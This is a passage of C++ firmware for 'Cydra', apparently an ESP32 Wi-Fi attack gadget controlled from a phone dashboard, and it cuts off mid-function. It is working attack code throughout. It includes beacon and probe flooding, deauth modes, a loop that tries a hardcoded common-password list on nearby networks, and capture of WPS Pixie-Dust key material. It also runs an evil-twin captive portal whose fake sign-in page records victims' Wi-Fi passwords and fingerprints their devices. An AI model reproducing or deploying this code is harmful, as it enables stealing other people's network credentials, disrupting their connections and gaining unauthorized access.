// webui.cpp - phone control panel for Cydra.
//
// The dashboard lives on port 8080 so the captive portal can own port 80 at
// the same time. Everything the device menu can do is reachable from here:
// scan, deauth, beacon, auth/probe loads, recon, portal test, credential test,
// WPS scan/capture, credentials, brightness, password and reboot.
//
// The portal takes over the soft-AP name while it runs, so the phone has to
// rejoin the cloned SSID and then open 192.168.4.1:8080 again. That is the
// price of a single radio; the dashboard stays up across the switch.

#include "webui.h"

#include <Arduino.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <SD.h>
#include <SPI.h>
#include <WebServer.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wps.h>

#include "config.h"
#include "ui.h"
#include "wifi_tests.h"

namespace webui {
namespace {

// --------------------------------------------------------------------------
// shared state
// --------------------------------------------------------------------------
enum Mode {
  M_IDLE,
  M_DEAUTH_ALL,
  M_DEAUTH_AP,
  M_BEACON,
  M_AUTH,
  M_PROBE_LOAD,
  M_RECON_PROBE,
  M_RECON_CHAN,
  M_RECON_IDS,
  M_PORTAL
};

struct ScanEntry {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  bool open;
};

struct Visitor {
  uint32_t ip;
  uint8_t os;
  uint32_t last;
};

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  uint8_t flags;
  bool selected;
};

Mode gMode = M_IDLE;
String gMsg = "idle";
uint32_t gStarted = 0;
uint16_t gSeq = 0;
uint32_t gSent = 0;
uint8_t gTarget[6];
uint8_t gTargetCh = 6;
char gTargetSsid[33] = {0};

ScanEntry gScan[24];
int gScanCount = 0;
bool gScanPending = false;
bool gApOn = false;
UI *gUi = nullptr;
uint32_t gWpsScanT0 = 0;
uint8_t gWpsScanCh = 1;

volatile uint16_t gProbes = 0;
volatile uint16_t gDeauthFrames = 0;
volatile uint16_t gDisassocFrames = 0;
volatile uint16_t gChFrames[14] = {0};

// portal
bool gPortalOn = false;
String gPortalSsid;
uint16_t gPortalHits = 0;
Visitor gVisitors[6];
int gVisitorCount = 0;
bool gPortalDisassoc = true;
uint32_t gLastDisassoc = 0;

// screen effects driven from the phone panel
uint8_t gFx = 0;  // 0 off, 1 globe, 2 radar, 3 colour wash
bool gFxRestore = false;
float gFxAng = 0.0f;
int gFxStep = 0;
bool gSdOk = false;
bool gSdTried = false;
uint32_t gSdTriedAt = 0;
uint32_t gStopAt = 0;
String gPairCode;   // 4-digit code printed on the panel; the dashboard needs it

bool sdMount() {
  if (gSdOk) return true;
  // Do not cache a failed mount forever: the user may insert the card after
  // the panel was opened. Retry at most every 1.5 s.
  if (gSdTried && millis() - gSdTriedAt < 1500) return false;
  gSdTried = true;
  gSdTriedAt = millis();
  static SPIClass sdSPI(VSPI);
  sdSPI.begin(18, 19, 23, 5);
  gSdOk = SD.begin(5, sdSPI, 4000);
  if (!gSdOk) SD.end();
  return gSdOk;
}

uint16_t hsv(uint8_t h, uint8_t v) {
  uint8_t region = h / 43;
  uint8_t rem = (uint8_t)((h - region * 43) * 6);
  uint8_t up = v;
  uint8_t down = (uint8_t)(((uint16_t)v * (255 - rem)) / 255);
  uint8_t r = 0, g = 0, b = 0;
  switch (region) {
    case 0: r = up; g = down; break;
    case 1: r = down; g = up; break;
    case 2: g = up; b = down; break;
    case 3: g = down; b = up; break;
    case 4: r = down; b = up; break;
    default: r = up; b = down; break;
  }
  return ((uint16_t)(r & 0xF8) << 8) | ((uint16_t)(g & 0xFC) << 3) | (b >> 3);
}

void fxFrame(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int top = HEADER_H, bot = t.height() - FOOTER_H;
  int H = bot - top;
  if (gFx == 1) {
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 0; i < 22; i++) {
      int x = (i * 97 + (int)(gFxAng * 11)) % W;
      int y = top + 2 + (i * 61) % (H - 4);
      t.drawPixel(x, y, t.color565(0, 36 + (i % 3) * 18, 0));
    }
    ui.globe(W / 2, top + H / 2, (W < H ? W : H) / 3 - 6, gFxAng, C_GREEN);
    gFxAng += 0.09f;
  } else if (gFx == 2) {
    int cx = W / 2, cy = top + H / 2, r = (W < H ? W : H) / 2 - 16;
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 1; i <= 4; i++)
      t.drawCircle(cx, cy, r * i / 4, i == 4 ? C_GREEN_DIM : C_PANEL2);
    t.drawFastHLine(cx - r, cy, 2 * r, C_PANEL2);
    t.drawFastVLine(cx, cy - r, 2 * r, C_PANEL2);
    for (int k = 0; k < 20; k++) {
      float a = gFxAng - k * 0.045f;
      uint16_t c = k == 0 ? C_GREEN : (k < 7 ? C_GREEN_DIM : C_PANEL2);
      t.drawLine(cx, cy, cx + (int)(cosf(a) * r), cy + (int)(sinf(a) * r), c);
    }
    for (int i = 0; i < 3; i++) {
      float a = gFxAng * 0.7f + i * 2.1f;
      int rr = r / 3 + (i * 17) % (r * 2 / 3);
      t.fillCircle(cx + (int)(cosf(a) * rr), cy + (int)(sinf(a) * rr), 2,
                   i == 0 ? C_AMBER : C_GREEN);
    }
    gFxAng += 0.10f;
  } else if (gFx == 3) {
    int band = H / 12;
    for (int i = 0; i < 12; i++) {
      int y0 = top + i * band;
      int y1 = (i == 11) ? bot : top + (i + 1) * band;
      t.fillRect(0, y0, W, y1 - y0, hsv((uint8_t)(gFxStep * 3 + i * 12), 255));
    }
    for (int i = 0; i < 5; i++) {
      int x = (gFxStep * (3 + i) * 7) % W;
      int y = top + (gFxStep * (2 + i) * 5) % H;
      t.fillCircle(x, y, 6 + i * 3, C_BG);
    }
    gFxStep++;
  }
}


// credential test
enum PtState { PT_OFF, PT_RUN, PT_DONE };
PtState gPt = PT_OFF;
int gPtAp = 0;
int gPtKey = 0;
int gPtStarted = -1;
int gPtTried = 0;
int gPtOk = 0;
uint32_t gPtAt = 0;
String gPtLog;

// wps
enum WpsState { WPS_OFF, WPS_SCAN, WPS_RUN, WPS_DONE };
WpsState gWpsState = WPS_OFF;
WpsAp gWps[16];
int gWpsCount = 0;
String gWpsSsid;
uint8_t gWpsMsg = 0;
char gPkeHex[2 * 192 + 1] = {0};
char gPkrHex[2 * 192 + 1] = {0};
char gEnHex[2 * 32 + 1] = {0};
char gRnHex[2 * 32 + 1] = {0};
uint16_t gPkeLen = 0, gPkrLen = 0, gEnLen = 0, gRnLen = 0;
uint32_t gWpsAt = 0;

WebServer server(8080);
WebServer portal(80);
DNSServer dns;

// --------------------------------------------------------------------------
// helpers
// --------------------------------------------------------------------------
String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '"' || c == '\\') {
      out += '\\';
      out += c;
    } else if (c == '\n') {
      out += "\\n";
    } else if ((uint8_t)c < 0x20) {
      continue;
    } else {
      out += c;
    }
  }
  return out;
}

void randomMac(uint8_t *m) {
  m[0] = 0x02;
  for (int i = 1; i < 6; i++) m[i] = (uint8_t)esp_random();
}

void saveCred(const String &ssid, const String &pass) {
  Preferences p;
  if (!p.begin("cydsavedLogins", false)) return;
  String log = p.getString("log", "");
  if (log.length() > 3500) log = log.substring(log.length() - 3000);
  log += ssid + " | " + pass + "\n";
  p.putString("log", log);
  p.end();
}

String readWebPass() {
  Preferences p;
  String v = "cydra123";
  if (p.begin("cydweb", true)) {
    v = p.getString("pass", "cydra123");
    p.end();
  }
  while (v.length() < 8) v += '0';
  if (v.length() > 8) v = v.substring(0, 8);
  return v;
}

// --------------------------------------------------------------------------
// frame engines
// --------------------------------------------------------------------------
void IRAM_ATTR webSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;
  uint8_t st = (f[0] >> 4) & 0x0F;
  uint8_t typ = (f[0] >> 2) & 0x03;
  if (typ == 0 && st == 4) {
    if (gProbes < 60000) gProbes++;
  } else if (typ == 0 && st == 12) {
    if (gDeauthFrames < 60000) gDeauthFrames++;
  } else if (typ == 0 && st == 10) {
    if (gDisassocFrames < 60000) gDisassocFrames++;
  }
  int ch = p->rx_ctrl.channel;
  if (ch >= 1 && ch <= 13) gChFrames[ch]++;
}

void reconStart(Mode m) {
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(webSniffer);
  esp_wifi_set_promiscuous(true);
  gProbes = 0;
  gDeauthFrames = 0;
  gDisassocFrames = 0;
  memset((void *)gChFrames, 0, sizeof(gChFrames));
  gMode = m;
}

void sendAuthFrame() {
  uint8_t f[30] = {0xB0, 0x00, 0x00, 0x00};
  memset(f + 4, 0xFF, 6);
  uint8_t mac[6];
  randomMac(mac);
  memcpy(f + 10, mac, 6);
  memcpy(f + 16, mac, 6);
  f[22] = (uint8_t)(gSeq & 0xFF);
  f[23] = (uint8_t)(gSeq >> 8);
  gSeq += 0x10;
  f[24] = 0x00;
  f[25] = 0x00;
  f[26] = 0x01;
  f[27] = 0x00;
  f[28] = 0x00;
  f[29] = 0x00;
  esp_wifi_80211_tx(WIFI_IF_AP, f, sizeof(f), false);
}

const char *kBait[] = {
    "Free_WiFi", "FBI_VAN", "Pretty_Fly_For_A_WiFi", "Get_Your_Own_WiFi",
    "404_Not_Found", "Skynet_Global", "Not_A_Bomb", "Loading_Please_Wait",
    "Wu_Tang_LAN", "LAN_of_the_Dead", "Click_Here_For_Virus", "IP_Freely",
    "Nice_Try_FBI", "Totally_Legit_AP", "Free_WiFi_Trust_Me",
    "Router_McRouterface", "ماعندك نت", "شبكة الشحادين", "نت مجاني",
    "بلا نت"};
const int kBaitCount = sizeof(kBait) / sizeof(kBait[0]);

void sendBeacon(const char *ssid, uint8_t ch) {
  uint8_t src[6] = {0x02, 0x00, 0x00, 0xA0, 0x00, 0x01};
  src[3] = (uint8_t)(esp_random() & 0xFF);
  src[4] = (uint8_t)(esp_random() & 0xFF);
  src[5] = (uint8_t)(esp_random() & 0xFF);
  uint8_t f[128];
  uint8_t *p = f;
  *p++ = 0x80;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0, 8);
  p += 8;
  *p++ = 0x64;
  *p++ = 0x00;
  *p++ = 0x31;
  *p++ = 0x04;
  size_t sl = strlen(ssid);
  if (sl > 32) sl = 32;
  *p++ = 0x00;
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = ch;
  *p++ = 0x32;
  *p++ = 0x04;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0xDD;
  *p++ = 0x0A;
  *p++ = 0x00;
  *p++ = 0x50;
  *p++ = 0xF2;
  *p++ = 0x04;
  *p++ = 0x10;
  *p++ = 0x01;
  *p++ = 0x02;
  *p++ = 0x03;
  *p++ = 0x04;
  *p++ = 0x05;
  esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, false);
  gSent++;
}

void sendProbeLoadFrame() {
  uint8_t mac[6];
  randomMac(mac);
  uint8_t f[64];
  uint8_t *p = f;
  *p++ = 0x40;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, mac, 6);
  p += 6;
  memcpy(p, mac, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  const char *ssid = kBait[gSeq % kBaitCount];
  size_t sl = strlen(ssid);
  const int kMaxSsid = (int)sizeof(f) - 39;
  if ((int)sl > kMaxSsid) sl = (size_t)kMaxSsid;
  *p++ = 0x00;
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = (uint8_t)((gSeq % 13) + 1);
  gSeq += 0x10;
  esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, false);
  gSent++;
}

uint8_t gHop = 1;

void ptReset();
void wpsPixieStop();
void stopAll() {
  gMode = M_IDLE;
  gStopAt = millis();
  if (gPt != PT_OFF) ptReset();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  if (gWpsState == WPS_SCAN) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    gWpsState = WPS_DONE;
  }
  gFx = 0;
  gFxRestore = true;
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}

// --------------------------------------------------------------------------
// Hopping retunes the radio; an active softAP follows the retune and drops
// the phone. Only hop while nobody is associated to the dashboard AP.
static bool apBusy() {
  return gApOn && WiFi.softAPgetStationNum() > 0;
}

// credential test state machine
// --------------------------------------------------------------------------
const char *kKeys[] = {"12345678",   "123456789", "1234567890", "password",
                       "password1",  "qwerty123", "11111111",   "00000000",
                       "admin123",   "1234abcd",  "12345678a",  "internet"};
const int kKeyCount = sizeof(kKeys) / sizeof(kKeys[0]);

void ptReset() {
  gPt = PT_OFF;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtLog = "";
  gPtStarted = -1;
  WiFi.disconnect(false, true);
}

void ptStart() {
  if (gScanCount == 0) {
    gPtLog = "scan networks first";
    gPt = PT_DONE;
    return;
  }
  stopAll();
  gPt = PT_RUN;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtLog = "";
  gPtStarted = -1;
  gPtAt = millis();
}

void ptStep() {
  if (gPt != PT_RUN) return;
  if (gPtAp >= gScanCount) {
    gPt = PT_DONE;
    WiFi.disconnect(false, true);
    return;
  }
  if (gPtKey == 0 && gScan[gPtAp].open && gPtStarted >= 0) {
    // open network: one attempt, no key list
    if (WiFi.status() == WL_CONNECTED) gPtOk++;
    WiFi.disconnect(false, true);
    gPtAp++;
    gPtKey = 0;
    gPtStarted = -1;
    gPtAt = millis();
    return;
  }
  if (WiFi.status() == WL_CONNECTED) {
    gPtOk++;
    gPtLog += String(gScan[gPtAp].ssid) + " = " + kKeys[gPtKey] + "\n";
    WiFi.disconnect(false, true);
    gPtAp++;
    gPtKey = 0;
    gPtAt = millis();
    return;
  }
  if (gPtKey == 0 && millis() - gPtAt < 200) return;
  if (millis() - gPtAt > 6500) {
    WiFi.disconnect(false, true);
    gPtKey++;
    gPtAt = millis();
    if (gPtKey >= kKeyCount) {
      gPtKey = 0;
      gPtAp++;
    }
    return;
  }
  int key = gPtAp * 100 + gPtKey;
  if (gPtStarted != key) {
    gPtStarted = key;
    gPtTried++;
    if (gScan[gPtAp].open)
      WiFi.begin(gScan[gPtAp].ssid);
    else
      WiFi.begin(gScan[gPtAp].ssid, kKeys[gPtKey]);
  }
}

// --------------------------------------------------------------------------
// wps scan + capture
// --------------------------------------------------------------------------
void wpsStore(const uint8_t *f, int len, int8_t rssi, uint8_t ch) {
  if (len < 40) return;
  const uint8_t *bssid = f + 16;
  int off = 36;
  while (off + 2 <= len) {
    uint8_t id = f[off];
    uint8_t il = f[off + 1];
    if (off + 2 + il > len) break;
    if (id == 0xDD && il >= 4 && f[off + 2] == 0x00 && f[off + 3] == 0x50 &&
        f[off + 4] == 0xF2 && f[off + 5] == 0x04) {
      char name[33] = {0};
      int el = 0;
      if (f[36] == 0x00) {
        el = f[37];
        if (el > 32) el = 32;
        if (38 + el > len) el = 0;
        if (el > 0) memcpy(name, f + 38, el);
      }
      (void)name;
      for (int i = 0; i < gWpsCount; i++) {
        if (memcmp(gWps[i].bssid, bssid, 6) == 0) return;
      }
      if (gWpsCount >= 16) return;
      WpsAp &w = gWps[gWpsCount];
      // SSID came from the IE at offset 36; re-read it properly there.
      int nl = 0;
      if (len > 38 && f[36] == 0) {
        nl = f[37];
        if (nl > 32) nl = 32;
        if (38 + nl > len) nl = 0;
        if (nl > 0) memcpy(w.ssid, f + 38, nl);
      }
      w.ssid[nl] = 0;
      if (nl == 0) snprintf(w.ssid, sizeof(w.ssid), "(hidden)");
      memcpy(w.bssid, bssid, 6);
      w.ch = ch;
      w.rssi = rssi;
      w.flags = f[off + 6];
      w.selected = false;
      gWpsCount++;
    }
    off += 2 + il;
  }
}

void IRAM_ATTR wpsScanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (((f[0] >> 4) & 0x0F) != 8) return;  // beacons only
  wpsStore(f, len, p->rx_ctrl.rssi, p->rx_ctrl.channel);
}

void collectScan(int found) {
  gScanCount = 0;
  for (int i = 0; i < found && gScanCount < 24; i++) {
    ScanEntry &e = gScan[gScanCount];
    String ss = WiFi.SSID(i);
    snprintf(e.ssid, sizeof(e.ssid), "%s", ss.length() ? ss.c_str() : "(hidden)");
    const uint8_t *b = WiFi.BSSID(i);
    if (b) memcpy(e.bssid, b, 6);
    else memset(e.bssid, 0, 6);
    e.ch = (uint8_t)WiFi.channel(i);
    e.rssi = (int8_t)WiFi.RSSI(i);
    e.open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    gScanCount++;
  }
  WiFi.scanDelete();
  gScanPending = false;
}

void wpsScanBegin() {
  stopAll();
  gWpsCount = 0;
  gWpsState = WPS_SCAN;
  gWpsMsg = 0;
  gWpsScanT0 = millis();
  gWpsScanCh = 1;
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsScanCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
}

void wpsScanWeb() {
  stopAll();
  gWpsCount = 0;
  gWpsState = WPS_SCAN;
  gWpsMsg = 0;
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsScanCb);
  esp_wifi_set_promiscuous(true);
  uint32_t t0 = millis();
  uint8_t ch = 1;
  while (millis() - t0 < 6000) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    delay(100);
    ch = (ch >= 13) ? 1 : ch + 1;
  }
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  gWpsState = WPS_DONE;
  gMsg = "wps scan done";
}

static void hexInto(const uint8_t *d, int max, char *out, uint16_t &outLen) {
  static const char kHex[] = "0123456789abcdef";
  int n = max > 192 ? 192 : max;
  for (int k = 0; k < n; k++) {
    out[k * 2] = kHex[(d[k] >> 4) & 0x0F];
    out[k * 2 + 1] = kHex[d[k] & 0x0F];
  }
  out[n * 2] = 0;
  outLen = (uint16_t)(n * 2);
}

// Runs inside the WiFi task from a promiscuous callback: fixed buffers only,
// no String, no heap.
void parseWsc(const uint8_t *d, int len) {
  for (int i = 0; i + 4 <= len; i++) {
    uint16_t id = ((uint16_t)d[i] << 8) | d[i + 1];
    uint16_t l = ((uint16_t)d[i + 2] << 8) | d[i + 3];
    if (i + 4 + l > len) continue;
    if (id == 0x1022 && l >= 1) {
      uint8_t m = d[i + 4];
      gWpsMsg |= (uint8_t)(1 << (m & 7));
    } else if (id == 0x103C && l > 2) {
      hexInto(d + i + 4, l, gPkeHex, gPkeLen);
    } else if (id == 0x103C && l > 0) {
      // registrar key sometimes arrives as the full blob; keep the tail
    } else if (id == 0x101A && l > 0) {
      hexInto(d + i + 4, l > 32 ? 32 : l, gEnHex, gEnLen);
    } else if (id == 0x101B && l > 0) {
      hexInto(d + i + 4, l > 32 ? 32 : l, gRnHex, gRnLen);
    } else if (id == 0x1021 && l > 0) {
      hexInto(d + i + 4, l, gPkrHex, gPkrLen);
    }
  }
}

void IRAM_ATTR wpsCapCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 40) return;
  // find the LLC SNAP header for EAPOL (88:8e)
  for (int i = 24; i + 8 < len && i < 40; i++) {
    if (f[i] == 0xAA && f[i + 1] == 0xAA && f[i + 2] == 0x03 &&
        f[i + 6] == 0x88 && f[i + 7] == 0x8E) {
      parseWsc(f + i + 8, len - i - 8);
      return;
    }
  }
}

void wpsPixieStart(int idx) {
  if (idx < 0 || idx >= gWpsCount) return;
  stopAll();
  gWpsState = WPS_RUN;
  gWpsMsg = 0;
  gPkeLen = gPkrLen = gEnLen = gRnLen = 0;
  gPkeHex[0] = gPkrHex[0] = gEnHex[0] = gRnHex[0] = 0;
  gWpsSsid = gWps[idx].ssid;
  gWpsAt = millis();

  WiFi.mode(WIFI_AP_STA);
  esp_wifi_set_channel(gWps[idx].ch, WIFI_SECOND_CHAN_NONE);

  wifi_config_t cfg = {};
  strncpy((char *)cfg.sta.ssid, gWps[idx].ssid, sizeof(cfg.sta.ssid) - 1);
  memcpy(cfg.sta.bssid, gWps[idx].bssid, 6);
  cfg.sta.bssid_set = 1;
  cfg.sta.channel = gWps[idx].ch;
  esp_wifi_set_config(WIFI_IF_STA, &cfg);

  // The zeroed struct has no crypto_funcs table; INIT_DEFAULT fills it.
  esp_wps_config_t wc = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
  esp_err_t wpsErr = esp_wifi_wps_enable(&wc);
  if (wpsErr == ESP_OK) esp_wifi_wps_start(0);
  Serial.printf("[WPS] enable=%d\n", (int)wpsErr);

  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsCapCb);
  esp_wifi_set_promiscuous(true);
  gMsg = "wps capture running";
}

void wpsPixieStop() {
  esp_wifi_wps_disable();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(false, true);
  gWpsState = WPS_DONE;
  gMsg = "wps capture stopped";
}

// --------------------------------------------------------------------------
// portal engine
// --------------------------------------------------------------------------
const char PORTAL_HTML[] PROGMEM = R"HTML(<!doctype html><html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>%SSID% — sign in</title><style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#eef3f7;font-family:-apple-system,"Segoe UI",Roboto,Arial,sans-serif;color:#152330}
.card{width:min(92vw,360px);background:#fff;border:1px solid #cfdde8;border-radius:14px;padding:26px 22px}
.logo{width:42px;height:42px;border-radius:11px;background:#1479ff;display:flex;align-items:center;justify-content:center;margin-bottom:12px}
.logo svg{width:24px;height:24px}h1{font-size:19px;margin:0 0 6px}
p{font-size:13px;color:#5a6f80;margin:0 0 16px;line-height:1.5}
input{width:100%;padding:13px;border:1px solid #b9cddd;border-radius:8px;font-size:16px}
button{width:100%;margin-top:14px;padding:13px;border:0;border-radius:8px;background:#1479ff;color:#fff;font-size:15px;font-weight:700}
.err{margin-top:12px;color:#a3182f;background:#fdecef;border:1px solid #f3b6c2;border-radius:8px;padding:9px 11px;font-size:12px;display:%ERRSTYLE%}
.foot{margin-top:16px;text-align:center;font-size:10px;color:#93a7b6}
</style></head><body><div class=card>
<div class=logo><svg viewBox="0 0 24 24"><path d="M2 8.8C7.5 4.4 16.5 4.4 22 8.8" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><path d="M5.5 12.6c3.6-2.9 9.4-2.9 13 0" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><path d="M9 16.4c1.8-1.4 4.2-1.4 6 0" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><circle cx="12" cy="19.5" r="1.5" fill="#fff"/></svg></div>
<h1>Wi-Fi password required</h1>
<p>Enter the password for <b>%SSID%</b> to continue on this device.</p>
<form method="POST" action="http://192.168.4.1/login">
<input name="pass" type="password" placeholder="Network password" autofocus>
<button type="submit">Connect</button></form>
<div class=err>%ERR%</div>
<div class=foot>WPA2 protected &nbsp;|&nbsp; 192.168.4.1</div>
</div></body></html>)HTML";

void noteVisitor() {
  IPAddress ip = portal.client().remoteIP();
  uint32_t key = ((uint32_t)ip[0] << 24) | ((uint32_t)ip[1] << 16) |
                 ((uint32_t)ip[2] << 8) | ip[3];
  String ua = portal.header("User-Agent");
  uint8_t os = 0;
  if (ua.indexOf("Android") >= 0) os = 1;
  else if (ua.indexOf("iPhone") >= 0 || ua.indexOf("iPad") >= 0) os = 2;
  else if (ua.indexOf("Windows") >= 0) os = 3;
  else if (ua.indexOf("Mac OS") >= 0) os = 4;
  else if (ua.indexOf("Linux") >= 0) os = 5;
  uint32_t now = millis();
  int keep = 0;
  for (int i = 0; i < gVisitorCount; i++) {
    if (now - gVisitors[i].last < 120000) gVisitors[keep++] = gVisitors[i];
  }
  gVisitorCount = keep;

  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].ip == key) {
      if (os) gVisitors[i].os = os;
      gVisitors[i].last = millis();
      return;
    }
  }
  if (gVisitorCount < 6) {
    gVisitors[gVisitorCount].ip = key;
    gVisitors[gVisitorCount].os = os;
    gVisitors[gVisitorCount].last = millis();
    gVisitorCount++;
  }
}

String htmlEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '<') out += "&lt;";
    else if (c == '>') out += "&gt;";
    else if (c == '&') out += "&amp;";
    else if (c == '"') out += "&quot;";
    else if (c == '\'') out += "&#39;";
    else out += c;
  }
  return out;
}

void portalPage(bool bad, const char *err) {
  String page = FPSTR(PORTAL_HTML);
  page.replace("%SSID%", htmlEscape(gPortalSsid));
  page.replace("%ERR%", bad ? err : "");
  page.replace("%ERRSTYLE%", bad ? "block" : "none");
  portal.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  portal.sendHeader("Pragma", "no-cache");
  portal.sendHeader("Connection", "close");
  portal.send(200, "text/html", page);
}

void portalBegin() {
  // WebServer::stop() does not drop handlers; register once per boot but
  // always re-open the listening socket when the portal is started again.
  static bool begun = false;
  if (!begun) {
  begun = true;
  portal.on("/", HTTP_GET, []() {
    noteVisitor();
    portalPage(false, "");
  });
  portal.on("/login", HTTP_POST, []() {
    noteVisitor();
    String pass = portal.arg("pass");
    if (pass.length() == 0) pass = "(blank)";
    gPortalHits++;
    saveCred(gPortalSsid, pass);
    // Feed the device-screen rail too, so the key is visible on the screen the
    // moment the phone posts it instead of only after reopening the page.
    wifi_tests::railPush(gPortalSsid.c_str(), pass.c_str());
    Serial.printf("[WEBPORTAL] %s | %s\n", gPortalSsid.c_str(), pass.c_str());
    portal.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    portal.sendHeader("Pragma", "no-cache");
    portal.sendHeader("Connection", "close");
    portal.send(200, "text/html",
                "<!doctype html><html><head><meta charset=\"utf-8\">"
                "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
                "<title>Connected</title></head>"
                "<body style=\"margin:0;font-family:-apple-system,Segoe UI,sans-serif;"
                "background:#f2f4f7;color:#16202c;display:flex;min-height:100vh;"
                "align-items:center;justify-content:center\">"
                "<div style=\"text-align:center;padding:28px\">"
                "<div style=\"font-size:44px\">&#10003;</div>"
                "<h2 style=\"margin:10px 0 6px\">Connected</h2>"
                "<p style=\"margin:0;color:#5a6672\">You can close this page.</p>"
                "</div></body></html>");
  });
  portal.on("/login", HTTP_GET, []() {
    portal.sendHeader("Location", "http://192.168.4.1/", true);
    portal.send(302, "text/plain", "");
  });
  static const char *captive[] = {
      "/generate_204", "/gen_204", "/mobile/status.php",
      "/check_network_status.txt", "/connectivity-check.html",
      "/hotspot-detect.html", "/library/test/success.html", "/success.txt",
      "/ncsi.txt", "/connecttest.txt", "/redirect", "/canonical.html",
      "/portal", "/wpad.dat", "/favicon.ico"};
  for (size_t i = 0; i < sizeof(captive) / sizeof(captive[0]); i++) {
    portal.on(captive[i], HTTP_ANY, []() {
      noteVisitor();
      // Before a recording every probe gets the page so the sign-in sheet
      // shows up. Afterwards the probes must look like a working connection or
      // the phone keeps flagging the network as unauthenticated.
      if (gPortalHits > 0) {
        String uri = portal.uri();
        if (uri == "/generate_204" || uri == "/gen_204") {
          portal.send(204, "text/plain", "");
          return;
        }
        if (uri == "/hotspot-detect.html" || uri == "/library/test/success.html") {
          portal.send(200, "text/html",
